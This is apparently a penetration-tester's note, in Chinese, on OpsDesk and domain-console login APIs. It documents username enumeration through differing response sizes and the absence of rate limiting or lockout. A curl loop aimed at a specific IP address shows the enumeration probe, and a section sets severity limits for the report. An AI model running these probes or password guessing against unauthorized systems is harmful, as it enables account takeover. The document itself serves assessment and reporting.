# OpsDesk / 域名检测控制台登录面判据

## 端面
| 入口 | 用途 |
|---|---|
| `POST https://<HOST>:18088/api/auth/login` | OpsDesk Web 登录 |
| `POST https://<HOST>:18088/api/auth/app-login` | OpsDesk 安卓端登录 |
| `POST https://<HOST>:18090/api/probe-auth/login` | 域名检测控制台登录 |

## 关键发现 1：app-login 是账号存在性预言
```
admin + 任意口令        → 401  34B  {"detail":"账号或密码错误"}
zzz_nouser_999 + 任意   → 401  52B  {"detail":"请先在网页后台设置安卓密码"}
```
两个分支都 401，**只能靠 size/文案区分**；34B 分支证明：
1. 账号存在；
2. 该账号已配置安卓密码（即攻击面真实存在）。

对照：`/api/auth/login` 与 `/api/probe-auth/login` 对存在/不存在账号返回同一 34B 文案，**不枚举**。

## 关键发现 2：三接口均无频控/锁定
- app-login 15 次错误 → 15×(401, 34B)，无 429、无验证码、无"账号锁定"文案；
- login 12 次、probe-auth/login 12 次 → 同形；
- 单次响应 ~0.55s → 串行约 100 次/分钟。

## 判据脚本
```bash
H=182.16.13.235
for ep in ":18088/api/auth/login" ":18088/api/auth/app-login" ":18090/api/probe-auth/login"; do
  echo "== $ep"
  for u in admin zzz_nouser_999; do
    printf '%s -> ' "$u"
    curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
      -X POST "https://$H$ep" -H 'Content-Type: application/json' \
      -d "{\"username\":\"$u\",\"password\":\"x\"}"
  done
done
```
出现 34B vs 52B 差异 = 枚举点；全部同形 = 无非授权差异。

## 报告定性与边界
- 单独看：medium（信息泄露 + 可无限爆破，未取得会话）。
- 组合看：它是「admin 账号 + 无频控」的入口面，一旦字典命中即升级为后台接管（critical）。
- 未命中时**不要**写成"可接管后台"，只能写"可无限次口令尝试 + 账号存在性确认"。